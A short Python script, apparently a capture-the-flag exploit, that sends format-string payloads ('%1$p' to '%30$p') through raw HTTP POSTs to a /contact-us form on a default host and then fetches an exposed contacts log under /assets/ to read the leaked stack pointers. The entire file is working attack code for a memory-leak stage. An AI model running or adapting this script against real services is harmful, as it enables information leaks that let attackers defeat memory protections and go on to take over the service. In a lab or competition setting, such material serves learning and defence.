import socket, time, re, sys

HOST = sys.argv[1] if len(sys.argv)>1 else "worker01.flag4jobs.live"
PORT = int(sys.argv[2]) if len(sys.argv)>2 else 12582

def raw(req_bytes, timeout=2.0):
    s = socket.create_connection((HOST, PORT), timeout=5)
    s.sendall(req_bytes)
    data=b""
    s.settimeout(timeout)
    try:
        while True:
            c=s.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    s.close()
    return data

def post_contact(payload, timeout=2.0):
    body=b"email="+payload
    req=(b"POST /contact-us HTTP/1.1\r\nHost: x\r\nContent-Type: application/x-www-form-urlencoded\r\n"
         b"Content-Length: "+str(len(body)).encode()+b"\r\nConnection: close\r\n\r\n"+body)
    return raw(req, timeout=timeout)

def get_asset(path, timeout=2.0):
    req=(f"GET /assets/{path} HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n").encode()
    return raw(req, timeout=timeout)

def parse_last_contact_value(log_body):
    matches = re.findall(br"We will contact you at '(.*?)'?\.", log_body, flags=re.DOTALL)
    if not matches:
        matches = re.findall(br"We will contact you at '(.*)", log_body, flags=re.DOTALL)
    return matches[-1] if matches else None

# leak arg pointers
for i in range(1,31):
    payload=("%"+str(i)+"$p").encode()
    post_contact(payload)
    time.sleep(0.05)
log=get_asset("logs/contacts.log")
print(log.decode(errors='replace')[-4000:])